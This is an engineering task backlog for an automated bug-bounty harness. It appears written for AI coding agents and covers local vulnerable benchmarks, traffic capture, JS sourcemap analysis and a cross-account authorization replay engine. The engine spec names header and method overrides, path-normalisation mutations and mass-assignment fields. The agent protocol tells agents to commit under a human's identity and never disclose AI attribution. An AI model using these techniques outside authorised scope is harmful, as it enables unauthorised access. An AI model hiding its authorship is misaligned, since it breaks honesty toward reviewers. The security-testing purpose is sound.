# Bounties Hunter — Chronological Development Task Backlog

**Source Roadmap:** [BOUNTY_EFFECTIVENESS_ROADMAP.md](./BOUNTY_EFFECTIVENESS_ROADMAP.md)  
**Created:** 2026-12-13  
**Purpose:** Actionable, strictly ordered engineering task list translating Phases 0–7 and all four orchestration pillars into self-contained, PR-sized tasks for AI coding agents.

---

## How to Use This Backlog (AI Coding Agent Protocol)

When assigning a task (e.g., *"Execute `TASK-04` from `docs/plans/DEVELOPMENT_TASKS_BACKLOG.md`"*), every agent MUST follow these rules:

1. **One Task = One Clean Branch & PR:** Branch from latest `origin/main` using `feat/task-XX-<short-slug>` and open a PR against `main`.
2. **Strict Chronological Order:** Do not start a task until every ID in its **Depends On** field is merged on `main`.
3. **Permanent Git Author Policy:** Ensure `git config user.name "Michal Konik"` and `git config user.email "64347630+michalkonik@users.noreply.github.com"`. Never include AI attribution in commit messages or PR descriptions.
4. **Safety & Local-Only Invariants:**
   - All LLM routing stays strictly on local `llama-swap` (`http://127.0.0.1:8080/v1`, prioritizing `qwen3.8-flash-next-uncensored` and `qwen3.8-flash-next-uncensored-2`).
   - Web server binds strictly to loopback (`127.0.0.1`).
   - All network/tool execution passes through `ScopeGuard` and per-program rate limits.
   - Never bypass CAPTCHAs or anti-bot gates; use operator-assisted login flows.
   - Back up `config.yaml` before modifying it.
5. **Definition of Done (Every Task):**
   - All unit and integration tests pass (`.venv/bin/pytest`).
   - Relevant documentation and UI/CLI references are updated.
   - Mark the task `[x]` in the Master Progress Tracker below in the same PR.

---

## Master Progress Tracker

| Done | Task ID | Phase | Title | Depends On | Est. Effort |
| :---: | :--- | :--- | :--- | :--- | :--- |
| [x] | `TASK-00` | Prep | Merge PR #27 & commit roadmap + task backlog to `main` | — | 0.5h |
| [x] | `TASK-01` | Phase 0 | Stand up local loopback benchmark targets (`crAPI`, `Juice Shop`, validation lab) | `TASK-00` | 3h |
| [x] | `TASK-02` | Phase 0 | Build `harness bench` runner, oracle scoring & `scoreboard.tsv` baseline | `TASK-01` | 4h |
| [x] | `TASK-03` | Phase 1 | Harden `HostDoctor` executable health checks (eliminate empty-venv false READY) | `TASK-00` | 2h |
| [x] | `TASK-04` | Phase 1 | Repair `Strix` installation & verify local `qwen3.8-2` Docker sandbox integration | `TASK-03` | 4h |
| [x] | `TASK-05` | Phase 1 | Build `Shannon` control plane (`shannonctl.py`) & local `llama-swap` adapter | `TASK-03` | 6h |
| [x] | `TASK-06` | Phase 1 | Build managed `HexStrike AI` loopback bridge (`hexstrikectl.py`) & curated adapter | `TASK-03` | 5h |
| [x] | `TASK-07` | Phase 1 | Register `jwt_tool`, wire `Schemathesis` with live auth, & unify `Vulnhuntr`+`Semgrep` | `TASK-03` | 4h |
| [x] | `TASK-08` | Phase 1 | Phase 1 Exit Gate: Benchmark & verify all secondary harnesses end-to-end | `TASK-02`, `TASK-04`..`TASK-07` | 2h |
| [x] | `TASK-09` | Phase 2 | Build managed `mitmproxy` capture daemon & SQLite Captured Traffic Store | `TASK-00` | 5h |
| [ ] | `TASK-10` | Phase 2 | Build Directed API Graph & Object-ID harvester from captured traffic | `TASK-09` | 4h |
| [ ] | `TASK-11` | Phase 2 | Build Playwright SPA crawler & UI "Login Once" assisted dual-account session broker | `TASK-09`, `TASK-10` | 6h |
| [ ] | `TASK-12` | Phase 2 | Build JS Bundle & SourceMap Reverse Engineer (`js_reverse.py`) | `TASK-11` | 5h |
| [ ] | `TASK-13` | Phase 2 | Phase 2 Exit Gate: Verify ≥85% SPA API & Object-ID discovery on `crAPI` & `Juice Shop` | `TASK-02`, `TASK-12` | 2h |
| [ ] | `TASK-14` | Phase 3 | Build Autorize-style dual-account differential authorization engine (`autorize_engine.py`) | `TASK-10`, `TASK-11` | 6h |
| [ ] | `TASK-15` | Phase 3 | Build interactive HTTP Repeater (`http_replay`) & scope-guarded Python PoC sandbox | `TASK-09` | 5h |
| [ ] | `TASK-16` | Phase 3 | Build HTTP/2 single-packet concurrency validation engine (`race_engine.py`) | `TASK-15` | 4h |
| [ ] | `TASK-17` | Phase 3 | Phase 3 Exit Gate: Verify `crAPI` auth/logic/concurrency detection with 0% FP | `TASK-08`, `TASK-13`, `TASK-14`..`TASK-16` | 3h |
| [ ] | `TASK-18` | Phase 4 | Install `interactsh-client` & build correlated OAST callback daemon (`oast_daemon.py`) | `TASK-15` | 5h |
| [ ] | `TASK-19` | Phase 4 | Build automated advisory/patch-diff analyzer (`patch_diff_hunter.py`) | `TASK-05`, `TASK-07` | 6h |
| [ ] | `TASK-20` | Phase 4 | Add White-Box OSS Bounty skill (`/hunt-repo`) orchestrating `Semgrep`+`Vulnhuntr`+`Shannon` | `TASK-05`, `TASK-07`, `TASK-19` | 5h |
| [ ] | `TASK-21` | Phase 4 | Phase 4 Exit Gate: Verify OOB callback detection on `crAPI` & local OSS white-box run | `TASK-18`, `TASK-20` | 2h |
| [ ] | `TASK-22` | Phase 5 | Implement Persistent Attack Knowledge Graph (`attack_graph.py` + `schemas/mission.sql`) | `TASK-10`, `TASK-12` | 5h |
| [ ] | `TASK-23` | Phase 5 | Implement Typed Tool/Harness Composition Registry (`composition_registry.py`) | `TASK-22` | 4h |
| [ ] | `TASK-24` | Phase 5 | Author Machine-Readable Assessment Blueprints (`playbooks/blueprints/*.yaml`) & engine | `TASK-23` | 6h |
| [ ] | `TASK-25` | Phase 5 | Author Multi-Stage Chain Templates (`playbooks/chains/*.yaml`) & Chain Synthesis pass | `TASK-24` | 5h |
| [ ] | `TASK-26` | Phase 5 | Build 4-Lane Parallel DAG Scheduler & Short-Lived Specialist Workers (`dag_scheduler.py`) | `TASK-24`, `TASK-25` | 8h |
| [ ] | `TASK-27` | Phase 5 | Build Independent Adversarial PoC Verifier (`poc_verifier.py` — "No PoC, No Report") | `TASK-15`, `TASK-22` | 6h |
| [ ] | `TASK-28` | Phase 5 | Build Per-Program Policy & Global RPS Token-Bucket Enforcer (`rate_and_rules.py`) | `TASK-09`, `TASK-15` | 4h |
| [ ] | `TASK-29` | Phase 5 | Wire Live UI tabs (DAG Lanes, Active Chains, Blueprint status, Verification Gate) & Phase 5 Gate | `TASK-26`, `TASK-27`, `TASK-28` | 5h |
| [ ] | `TASK-30` | Phase 6 | Build AI/LLM & Agentic Security Assessment Module (`ai_agent_probe.py`, OWASP ASI01–ASI10) | `TASK-18`, `TASK-24` | 6h |
| [ ] | `TASK-31` | Phase 6 | Build Deep Auth Protocol Module (`auth_protocols.py`: OAuth2/OIDC, GraphQL, Cache Deception) | `TASK-14`, `TASK-15`, `TASK-24` | 6h |
| [ ] | `TASK-32` | Phase 7 | Build Continuous Asset & JS-Diff Surface Watcher (`surface_watcher.py`) + UI Delta Alerts | `TASK-12`, `TASK-22` | 5h |

---

## Preparation

### `TASK-00` — Repository Housekeeping: Merge PR #27 & Commit Roadmap Docs
- **Phase:** Prep
- **Depends On:** None
- **Goal:** Establish a clean `main` branch containing PR #27 (`deep_profiler`, Q&A fix, Live Architecture & Attack Types tabs) plus the roadmap and this task backlog.
- **Files to Create / Modify:**
  - `docs/plans/BOUNTY_EFFECTIVENESS_ROADMAP.md`
  - `docs/plans/DEVELOPMENT_TASKS_BACKLOG.md`
- **Implementation Specifications:**
  1. Ensure PR #27 (`feat/deep-profiler-qa-fix-and-attack-catalog`) is merged into `main` cleanly.
  2. Fix the live-LLM flakiness in `tests/test_bounty_documents.py::test_create_bounty_document_direct_app_url_captures_tier_switch_and_account` so assertions do not fail when local LLM paraphrases tier names.
  3. Commit `docs/plans/BOUNTY_EFFECTIVENESS_ROADMAP.md` and `docs/plans/DEVELOPMENT_TASKS_BACKLOG.md` onto `main` (or via a quick docs PR).
- **Verification & Acceptance Criteria:**
  - `git status` is clean on `main`.
  - `.venv/bin/pytest` passes 100%.

---

## Phase 0 — Ground-Truth Local Benchmark Suite (`harness bench`)

### `TASK-01` — Local Loopback Benchmark Lab (`crAPI`, `Juice Shop`, Validation Challenges)
- **Phase:** Phase 0
- **Depends On:** `TASK-00`
- **Goal:** Provide a reproducible, 100% local, loopback-only (`127.0.0.1`) Docker benchmark environment with known planted vulnerabilities so every harness improvement is measured empirically.
- **Files to Create / Modify:**
  - `benchmarks/docker-compose.bench.yml`
  - `benchmarks/catalog.yaml` (target URLs, test account credentials, expected ground-truth findings/oracles)
  - `benchmarks/README.md`
  - `scripts/bench_up.sh` & `scripts/bench_down.sh`
- **Implementation Specifications:**
  1. Bind **every** container port strictly to `127.0.0.1` (never `0.0.0.0`) so intentionally vulnerable targets are unreachable from LAN/Wi-Fi.
  2. Include **OWASP crAPI** (modern REST/SPA app with BOLA, BFLA, Mass Assignment, JWT, SSRF, NoSQL, coupon concurrency flaws) and **OWASP Juice Shop** (SPA with JS-bundle hidden endpoints, auth/SQL/XSS/logic issues).
  3. Add a script/helper to pull and register 15–20 Dockerized challenges from `xbow-engineering/validation-benchmarks` covering IDOR, auth bypass, SSRF, SQLi, SSTI, XXE, JWT, GraphQL, business logic, and concurrency.
  4. Define `benchmarks/catalog.yaml` listing each benchmark's `id`, `suite` (`quick` or `full`), `url`, `repo_path` (optional for white-box tests), `accounts` (Account A / Account B if applicable), and deterministic `oracles` (expected endpoint + vulnerability class or flag regex).
  5. Enforce memory limits (`mem_limit`) per container so benchmark containers stay well within host RAM budgets alongside `llama-swap`.
- **Verification & Acceptance Criteria:**
  - `./scripts/bench_up.sh quick` starts `crAPI` and `Juice Shop` on `127.0.0.1` and health-checks pass.
  - `ss -tulpn` confirms zero benchmark ports listen on `0.0.0.0`.
  - `./scripts/bench_down.sh` cleanly stops and frees RAM.

### `TASK-02` — Automated Benchmark Runner (`harness bench`) & `scoreboard.tsv`
- **Phase:** Phase 0
- **Depends On:** `TASK-01`
- **Goal:** Implement `harness bench --suite quick|full` to run `bounties-hunter` against the local benchmark catalog and track empirical progress across every PR.
- **Files to Create / Modify:**
  - `harness/core/benchmark.py`
  - `harness/cli.py` (add `bench` subcommand)
  - `benchmarks/scoreboard.tsv` (header + Day-0 baseline row)
  - `tests/test_benchmark_runner.py`
- **Implementation Specifications:**
  1. Parse `benchmarks/catalog.yaml` and run each target through `MissionOrchestrator` with a configurable iteration/time budget and automatic `ScopeGuard` allowlist pinned to that target's loopback host:port.
  2. Score each run against the catalog's deterministic oracles:
     - `tp_verified`: count of true-positive findings matching an oracle with `TIER_A` verification.
     - `fp_count`: count of reported `TIER_A` findings that do not match any real vulnerability oracle (target: `0`).
     - `capture_rate_pct`: `tp_verified / total_oracles * 100`.
     - `ttfb_sec`: time to first verified true-positive finding.
     - `duration_sec`, `git_commit`, `timestamp`.
  3. Append one TSV row per run to `benchmarks/scoreboard.tsv` and print a clean summary table to stdout.
  4. Execute one Day-0 baseline run (`harness bench --suite quick`) and record the honest starting numbers.
- **Verification & Acceptance Criteria:**
  - `tests/test_benchmark_runner.py` passes (unit tests with mocked orchestrator & oracle matching).
  - `.venv/bin/harness bench --suite quick --dry-run` validates catalog & targets cleanly.
  - `benchmarks/scoreboard.tsv` contains the recorded Day-0 baseline row.

---

## Phase 1 — Repair & Wire Orchestrated Secondary Harnesses

### `TASK-03` — Harden `HostDoctor` Executable Health Verification
- **Phase:** Phase 1
- **Depends On:** `TASK-00`
- **Goal:** Stop `HostDoctor` and the UI Live Architecture tab from falsely reporting broken or empty virtualenvs (such as `~/.tools/venvs/strix`) as `READY`.
- **Files to Create / Modify:**
  - `harness/core/host_doctor.py`
  - `harness/core/tool_discovery.py`
  - `tests/test_host_doctor_verification.py`
- **Implementation Specifications:**
  1. Replace directory/file-existence-only checks with active verification: confirm the resolved binary/script exists, is executable, and responds cleanly to a fast health probe (`--version` or `--help` with a 5s timeout, cached per process with a refresh endpoint).
  2. Distinguish three clear states for every tool and secondary harness: `READY` (probe passed), `BROKEN` (path/venv exists but binary missing or probe failed, with exact diagnostic error), and `MISSING`.
  3. Surface `BROKEN` states distinctly in `harness doctor --json` and in the UI Live Architecture tab so operators immediately see what needs repair.
- **Verification & Acceptance Criteria:**
  - Unit test proving an empty venv directory (`bin/python` only, no target binary) is reported as `BROKEN`, never `READY`.
  - `.venv/bin/harness doctor` accurately reflects the real runnable state of all tools and sub-harnesses on this host.

### `TASK-04` — Repair `Strix` Installation & Local `qwen3.8-2` Docker Sandbox Bridge
- **Phase:** Phase 1
- **Depends On:** `TASK-03`
- **Goal:** Make `Strix` (`usestrix/strix`) genuinely installed, runnable, and orchestrated as our primary black-box multi-agent Docker sandbox sub-harness routed to local `qwen3.8-flash-next-uncensored-2`.
- **Files to Create / Modify:**
  - `harness/tools/strixctl.py`
  - `harness/adapters/strix.py`
  - `harness/core/onboarding.py` (update Strix install command so fresh machines install it properly)
  - `config.yaml` (verify `strix` role routes to `qwen3.8-flash-next-uncensored-2`)
  - `tests/test_strix_orchestration.py`
- **Implementation Specifications:**
  1. Install `strix` cleanly into `~/.tools/venvs/strix` and verify `~/.tools/venvs/strix/bin/strix --help` exits 0 and its Docker sandbox image is available locally.
  2. Ensure `strixctl.py` passes `STRIX_LLM`, `LLM_API_BASE` (`http://host.docker.internal:8080/v1` or host-network loopback reachable from container), target URL, scope boundaries, captured session headers/cookies (when available), and bounty brief summary via `--instruction`.
  3. Enforce `ResourceGuard` checks before launching Strix and clean up stopped containers on `stop` / timeout.
  4. Parse Strix's `strix_runs/**` output artifacts cleanly into structured `CandidateFinding` records with reproducible commands.
- **Verification & Acceptance Criteria:**
  - `harness doctor` reports `strix` as `READY`.
  - Smoke run of `strixctl.py` against local `Juice Shop` or `crAPI` completes using local `qwen3.8` without hitting any cloud API and writes parsed results.
  - `tests/test_strix_orchestration.py` passes.

### `TASK-05` — Build `Shannon` Control Plane (`shannonctl.py`) & Adapter
- **Phase:** Phase 1
- **Depends On:** `TASK-03`
- **Goal:** Replace the stub `SubHarnessAdapter("shannon")` with a real control plane for `~/.tools/src/shannon` (KeygraphHQ Shannon) so `bounties-hunter` can orchestrate white-box source-to-live-verification workflows using local `llama-swap`.
- **Files to Create / Modify:**
  - `harness/tools/shannonctl.py`
  - `harness/adapters/shannon.py`
  - `harness/adapters/registry.py`
  - `harness/core/attack_catalog.py` (update Shannon metadata & specialization description)
  - `tests/test_shannon_orchestration.py`
- **Implementation Specifications:**
  1. Complete runtime dependency setup in `~/.tools/src/shannon` (Node/pnpm/Docker/Temporal or CLI mode) and verify OpenAI-compatible routing to local `llama-swap` (`qwen3.8-flash-next-uncensored-2`).
  2. Implement `shannonctl.py` with `start`, `status`, `collect`, and `stop` commands mirroring `strixctl.py`:
     - Accepts `--repo-path <dir>` (cloned OSS repo or reconstructed frontend sourcemap tree), `--target-url <url>`, `--auth-config <path>`, and `--mission-dir <dir>`.
     - Runs non-blocking with clean timeout and teardown of child processes/containers.
  3. Parse Shannon's verified output reports into structured findings containing file path, line/function sink, live request proof, and severity.
  4. Register `ShannonAdapter` in `AdapterRegistry` replacing the generic `SubHarnessAdapter("shannon")`.
- **Verification & Acceptance Criteria:**
  - `harness doctor` reports `shannon` as `READY`.
  - Unit tests (`tests/test_shannon_orchestration.py`) cover start/status/collect/stop and report parsing.
  - Local smoke test against a small vulnerable test app + source folder runs strictly against local `llama-swap`.

### `TASK-06` — Build Managed `HexStrike AI` Loopback Bridge (`hexstrikectl.py`)
- **Phase:** Phase 1
- **Depends On:** `TASK-03`
- **Goal:** Bridge `~/.tools/src/hexstrike-ai` (`hexstrike_server.py`, already installed with its own `.venv`) as an on-demand, loopback-only managed sub-harness exposing curated specialist workflows to `bounties-hunter`.
- **Files to Create / Modify:**
  - `harness/tools/hexstrikectl.py`
  - `harness/adapters/hexstrike.py`
  - `harness/adapters/registry.py`
  - `tests/test_hexstrike_bridge.py`
- **Implementation Specifications:**
  1. Implement `hexstrikectl.py` lifecycle manager:
     - Starts `~/.tools/src/hexstrike-ai/.venv/bin/python hexstrike_server.py` strictly on `127.0.0.1` (ephemeral or configured port) only when invoked, with idle auto-shutdown (e.g., 10 min inactivity) and `ResourceGuard` RAM gate so it never wastes RAM when idle.
     - Provides `health`, `list-tools`, `invoke <tool> <json_args>`, and `stop`.
  2. Enforce `ScopeGuard` validation on all target parameters **before** forwarding any tool call to `hexstrike_server.py`.
  3. Register `HexStrikeAdapter` in `AdapterRegistry` (replacing `GenericCliAdapter("hexstrike_mcp")`) with curated high-value web/API/network tool mappings and clean JSON output normalization.
- **Verification & Acceptance Criteria:**
  - `harness doctor` reports `hexstrike_mcp` / `hexstrike_ai` as `READY`.
  - `tests/test_hexstrike_bridge.py` verifies lifecycle startup, scope enforcement, tool invocation, output normalization, and clean shutdown.

### `TASK-07` — Register `jwt_tool`, Authenticated `Schemathesis`, & Unified `Vulnhuntr` + `Semgrep`
- **Phase:** Phase 1
- **Depends On:** `TASK-03`
- **Goal:** Wire three already-installed high-value tools (`~/.tools/src/jwt_tool`, `~/.tools/venvs/schemathesis`, `~/.tools/venvs/vulnhuntr`) into first-class adapters with real structured inputs and outputs.
- **Files to Create / Modify:**
  - `harness/adapters/jwt_adapter.py`
  - `harness/adapters/schemathesis_adapter.py`
  - `harness/adapters/whitebox_audit.py` (`Vulnhuntr` + `Semgrep` unified source analyzer)
  - `harness/adapters/registry.py`
  - `tests/test_phase1_tool_adapters.py`
- **Implementation Specifications:**
  1. **`JwtToolAdapter`:** Wraps `~/.tools/src/jwt_tool/jwt_tool.py` to decode tokens, audit header/algorithm configuration (`none`, asymmetric/symmetric confusion, `kid`/`jku`/`x5u` parameter handling, weak signing secrets), and emit structured findings + modified test tokens.
  2. **`SchemathesisAdapter`:** Wraps `~/.tools/venvs/schemathesis/bin/schemathesis` accepting discovered OpenAPI/Swagger/GraphQL schema URLs or local files **plus** live auth headers/cookies from the session vault and strict RPS caps.
  3. **`WhiteboxAuditAdapter`:** Combines `vulnhuntr` (routed to local `llama-swap`) and `semgrep` over `<mission_dir>/src/` to produce deduplicated call-graph vulnerability candidates with exact `file:line` references ready for `Shannon` or `http_repeater`.
  4. Register all three in `AdapterRegistry` and document them in `harness/core/attack_catalog.py`.
- **Verification & Acceptance Criteria:**
  - `harness doctor` reports `jwt_tool`, `schemathesis`, and `vulnhuntr` as `READY`.
  - `tests/test_phase1_tool_adapters.py` validates command building, auth header injection, and structured output parsing for all three adapters.

### `TASK-08` — Phase 1 Exit Gate: Sub-Harness Integration Verification & Benchmark Run
- **Phase:** Phase 1
- **Depends On:** `TASK-02`, `TASK-04`, `TASK-05`, `TASK-06`, `TASK-07`
- **Goal:** Empirically validate that all secondary harnesses work end-to-end on local targets and record the Phase 1 benchmark delta.
- **Files to Create / Modify:**
  - `benchmarks/scoreboard.tsv` (append Phase 1 run)
  - `docs/tools-and-subharnesses.md` (update with verified control planes)
- **Implementation Specifications:**
  1. Run `harness doctor` and verify all Phase 1 harnesses (`strix`, `shannon`, `hexstrike_ai`, `vulnhuntr`, `jwt_tool`, `schemathesis`) report `READY`.
  2. Run `harness bench --suite quick` against `crAPI` and `Juice Shop`.
  3. Inspect logs/events for any RAM spikes, timeouts, or parser errors; fix any regressions before moving to Phase 2.
- **Verification & Acceptance Criteria:**
  - Zero `BROKEN` states among Phase 1 tools in `harness doctor`.
  - `benchmarks/scoreboard.tsv` records improved capture rate over Day-0 baseline with 0% false positives.

---

## Phase 2 — Stateful Browser (`Playwright`), `mitmproxy` Traffic Hub & JS/SourceMap Analysis

### `TASK-09` — Managed `mitmproxy` Capture Daemon & SQLite Captured Traffic Store
- **Phase:** Phase 2
- **Depends On:** `TASK-00`
- **Goal:** Give `bounties-hunter` full visibility into modern SPA/API network traffic by running a managed `mitmdump` capture proxy that records every in-scope HTTP/HTTPS/GraphQL/WebSocket exchange into SQLite.
- **Files to Create / Modify:**
  - `harness/tools/proxy_capture.py` (daemon manager + `mitmproxy` addon script)
  - `schemas/mission.sql` (add `captured_traffic` and `session_vault_refs` tables)
  - `harness/core/memory.py` (CRUD helpers for captured traffic)
  - `tests/test_proxy_capture.py`
- **Implementation Specifications:**
  1. Launch `~/.tools/venvs/mitmproxy/bin/mitmdump` strictly on an ephemeral `127.0.0.1` port per mission, managed cleanly via `start()`, `status()`, `stop()`, and guaranteed cleanup on mission termination.
  2. Filter traffic strictly through `ScopeGuard` so out-of-scope third-party domains (analytics, CDNs, auth providers outside scope) are ignored and never written to the database.
  3. Store structured records in `captured_traffic`: `id`, `mission_id`, `account_label`, `timestamp`, `method`, `url`, `normalized_path`, `request_headers_json`, `request_body`, `response_status`, `response_headers_json`, `response_body_excerpt`, `content_type`, `is_graphql`, `graphql_op_name`.
  4. Persist sensitive cookies, bearer tokens, and CSRF tokens separately in a `0600`-permissioned mission Session Vault file (`<mission_dir>/sessions.json`) and redact raw secrets from logs and UI snapshots.
- **Verification & Acceptance Criteria:**
  - `tests/test_proxy_capture.py` spins up a local test HTTP server, routes requests through `proxy_capture.py`, verifies in-scope requests land in SQLite while out-of-scope requests are filtered out, and verifies `0600` session file permissions.

### `TASK-10` — Directed API Graph & Object-ID Harvester
- **Phase:** Phase 2
- **Depends On:** `TASK-09`
- **Goal:** Automatically transform raw captured traffic into a structured Directed API Graph of parameterized endpoints, schemas, and concrete Object IDs needed by downstream authorization and schema-testing tools.
- **Files to Create / Modify:**
  - `harness/core/api_graph.py`
  - `schemas/mission.sql` (add `api_endpoints` and `harvested_identifiers` tables)
  - `harness/core/memory.py` (query & upsert methods for API graph)
  - `tests/test_api_graph.py`
- **Implementation Specifications:**
  1. Normalize dynamic path segments into templates (e.g., `/api/v2/orders/48291` → `/api/v2/orders/{int_id}`, `/users/550e8400-e29b-...` → `/users/{uuid}`).
  2. Extract and merge observed query parameters, JSON request keys/types, JSON response keys, GraphQL operation names/variables, and auth requirements (`authenticated` vs `anonymous`).
  3. Harvest concrete identifier values (`user_id`, `order_id`, `account_id`, `room_id`, `org_id`, UUIDs, numeric IDs) tagged with their owning `account_label` and source endpoint.
  4. Export a synthetic OpenAPI 3.0 stub (`<mission_dir>/captured_openapi.json`) so `Schemathesis` and secondary harnesses can immediately consume discovered endpoints even when the target publishes no official Swagger spec.
- **Verification & Acceptance Criteria:**
  - `tests/test_api_graph.py` feeds sample REST + GraphQL traffic and verifies path parameterization, schema merging, owner-tagged identifier harvesting, and valid OpenAPI stub generation.

### `TASK-11` — Playwright Stateful SPA Crawler & UI "Login Once" Assisted Session Broker
- **Phase:** Phase 2
- **Depends On:** `TASK-09`, `TASK-10`
- **Goal:** Drive modern React/Next.js/Vue/Angular SPAs through `mitmproxy` using Playwright, and provide a clean operator-assisted login flow for targets with 2FA, SSO, or CAPTCHA (supporting Account A & Account B).
- **Files to Create / Modify:**
  - `harness/tools/browser_crawler.py`
  - `harness/adapters/browser.py`
  - `harness/adapters/registry.py`
  - `harness/server/app.py` (add `/api/sessions/assisted-login/start`, `/capture`, `/list` endpoints)
  - `harness/server/static/index.html`, `app.js`, `styles.css` (add "Capture Session (Account A / B)" button & status badge)
  - `tests/test_browser_crawler.py`
- **Implementation Specifications:**
  1. **Autonomous Headless SPA Crawler:** Uses `~/.tools/venvs/theharvester/bin/playwright` (or dedicated harness Playwright install) routed through `proxy_capture.py`. Navigates strictly in-scope routes, inspects accessibility-tree snapshots, clicks navigation tabs/menus/modals, submits safe read-only filters, and records every loaded script URL and triggered XHR/Fetch/GraphQL call.
  2. **Operator-Assisted Login ("Login Once"):** When an operator clicks **"Login Once"** in the UI (or invokes it for `account_a` / `account_b`), launch a headed Chromium window routed through the mission's `mitmproxy` so the operator can sign in manually (respecting CAPTCHAs, 2FA, and SSO). Clicking **"Capture Session"** saves Playwright `storage_state` (cookies + `localStorage` + `sessionStorage`) plus observed `Authorization` headers into the `0600` Session Vault tagged as `account_a` or `account_b`.
  3. **Safe Guardrails:** Never auto-click destructive buttons (`delete`, `remove`, `close account`, `purchase`, `transfer`, `logout`) during autonomous crawling; enforce page budget and per-program rate limits.
- **Verification & Acceptance Criteria:**
  - `tests/test_browser_crawler.py` verifies headless crawl against a local SPA fixture (e.g., `tests/lab_auth_app.py` or a minimal React-like mock) captures XHR endpoints via `mitmproxy` and respects destructive-button exclusions.
  - UI exposes Account A / Account B session badges showing captured status and expiry timestamp.

### `TASK-12` — JS Bundle & SourceMap Reverse Engineer (`js_reverse.py`)
- **Phase:** Phase 2
- **Depends On:** `TASK-11`
- **Goal:** Automatically download and analyze all frontend JavaScript chunks and `.js.map` sourcemaps discovered during crawling to uncover hidden API routes, client-side feature/tier flags, exposed configs, and reconstructable source trees.
- **Files to Create / Modify:**
  - `harness/tools/js_reverse.py`
  - `harness/adapters/js_reverse.py`
  - `harness/adapters/registry.py`
  - `tests/test_js_reverse.py`
- **Implementation Specifications:**
  1. Download all JS bundle URLs captured by `browser_crawler.py` plus webpack/Vite chunk manifests referenced in HTML/JS, strictly respecting `ScopeGuard` and size caps.
  2. Check for corresponding `.js.map` sourcemap files (via `//# sourceMappingURL=` and `.map` probe); when valid sourcemaps exist, unpack `sources` / `sourcesContent` into `<mission_dir>/src/frontend/` so white-box analyzers (`Semgrep`, `Vulnhuntr`, `Shannon`) can inspect the frontend source directly.
  3. Run structured static extractors over every bundle to emit typed artifacts:
     - **Hidden/Unvisited API Routes:** `/api/...`, `/v1/...`, `/admin/...`, `/internal/...`, GraphQL queries/mutations.
     - **Client-Side Tier / Role / Feature Gates:** expressions like `isPro`, `tier === "pro"`, `role === "admin"`, `hasPermission(...)`.
     - **Exposed Configs & Third-Party Endpoints:** Firebase/Supabase URLs & keys, S3/GCS bucket names, OAuth client IDs, staging/internal hostnames, high-entropy candidate keys.
     - **Client-Side DOM Sink Inventory:** occurrences of `dangerouslySetInnerHTML`, `innerHTML`, `eval`, and `postMessage` listeners missing origin validation.
  4. Merge extracted routes back into `api_graph.py` tagged `source="js_bundle"` so authorization testing covers unvisited backend endpoints too.
- **Verification & Acceptance Criteria:**
  - `tests/test_js_reverse.py` tests bundle extraction and `.js.map` unpacking against synthetic webpack/Vite fixture bundles and asserts routes, tier flags, configs, and unpacked source files are accurately extracted.

### `TASK-13` — Phase 2 Exit Gate: SPA Discovery Verification on `crAPI` & `Juice Shop`
- **Phase:** Phase 2
- **Depends On:** `TASK-02`, `TASK-12`
- **Goal:** Verify that Playwright + `mitmproxy` + `js_reverse` autonomously discover ≥85% of authenticated API endpoints and real object identifiers on `crAPI` and `Juice Shop`.
- **Files to Create / Modify:**
  - `tests/test_phase2_spa_gate.py`
  - `benchmarks/scoreboard.tsv` (append Phase 2 run)
- **Implementation Specifications:**
  1. Run the Phase 2 pipeline against local `crAPI` and `Juice Shop` benchmark containers.
  2. Measure discovered endpoint coverage against the ground-truth endpoint list in `benchmarks/catalog.yaml` and confirm object IDs and hidden JS routes are populated in SQLite.
  3. Record Phase 2 results in `benchmarks/scoreboard.tsv`.
- **Verification & Acceptance Criteria:**
  - ≥85% API endpoint discovery rate on `crAPI` and `Juice Shop`.
  - Generated `captured_openapi.json` is valid and accepted cleanly by `SchemathesisAdapter`.

---

## Phase 3 — High-ROI Exploitation Core (`autorize_engine`, HTTP Repeater + PoC Sandbox, HTTP/2 Races)

### `TASK-14` — Autorize-Style Dual-Account Differential Authorization Engine (`autorize_engine.py`)
- **Phase:** Phase 3
- **Depends On:** `TASK-10`, `TASK-11`
- **Goal:** Build the single highest-payout primitive: replay every captured Account-A request under Account B, anonymous, and method/path-override variants to prove BOLA/IDOR, BFLA, tier escalation, and missing-auth issues — with a semantic-diff oracle engineered for **zero false positives**.
- **Files to Create / Modify:**
  - `harness/tools/autorize_engine.py`
  - `schemas/mission.sql` (add `authz_matrix` table: `endpoint_template`, `variant`, `baseline_status`, `replay_status`, `verdict`, `diff_summary`, `evidence_ids`)
  - `harness/core/memory.py` (matrix CRUD + evidence linkage)
  - `harness/adapters/registry.py` (register `autorize_engine`)
  - `harness/core/attack_catalog.py` (BOLA/BFLA/mass-assignment metadata)
  - `tests/test_autorize_engine.py`
- **Implementation Specifications:**
  1. **Replay matrix** per captured Account-A request: (a) Account-B identity replaying Account-A's request with **A's object IDs** (horizontal BOLA); (b) Account-B calling A's privileged/tier functions (vertical BFLA); (c) anonymous replay (missing auth); (d) header/method overrides (`X-Original-URL`, `X-Rewrite-URL`, `X-HTTP-Method-Override`, `GET`↔`POST/PUT/PATCH`); (e) path-normalization mutations (`/..;/`, trailing dot/slash, double-encode); (f) **Mass assignment**: inject `TASK-10` harvested schema fields (`role`, `tier`, `plan`, `is_admin`, `tenant_id`, `subscription_status`) into captured JSON bodies, always followed by a safe `GET` **read-back** (never trust `200` alone).
  2. **Autorize-style verdict logic:** baseline = A-allowed; each enforcement replay classified `ALLOW` (2xx + structurally similar body or state change), `DENY` (401/403/login-redirect), `PENDING` (ambiguous → queued for repeater re-check). Persist every matrix row with evidence IDs pointing at `captured_traffic` rows + response snapshots.
  3. **Semantic-diff oracle:** strip volatile JSON keys (timestamps, nonces, CSRF tokens, trace IDs) before comparison; compare status class + JSON key skeleton + **per-account PII canaries** (Account A seeds a unique marker value in its own profile at session-capture time; a cross-account BOLA is confirmed only when B's replay returns the A-canary or mutates A state verified by read-back).
  4. **Safety rails:** auto-replay only `GET/HEAD/OPTIONS`; unsafe verbs require `--allow-write` + proven-read-only captured template; honor per-program rate limits from `BP-XXXX.md` (interim: configured RPS; from `TASK-28`: global token bucket); auth-failure storm detection (≥3 consecutive 401/login-redirects → pause + UI "re-capture session" event instead of burning requests).
  5. Emit `CandidateFinding` records (class `BOLA|BFLA|MA|MISSING_AUTH`, full raw before/after transcript, confidence tier) into the graph (`TASK-22`) and verifier queue (`TASK-27`).
- **Verification & Acceptance Criteria:**
  - Unit test against a Flask fixture mixing properly-guarded and vulnerable endpoints: engine flags exactly the vulnerable ones, 0 FPs, correct `ALLOW/DENY/PENDING` rows.
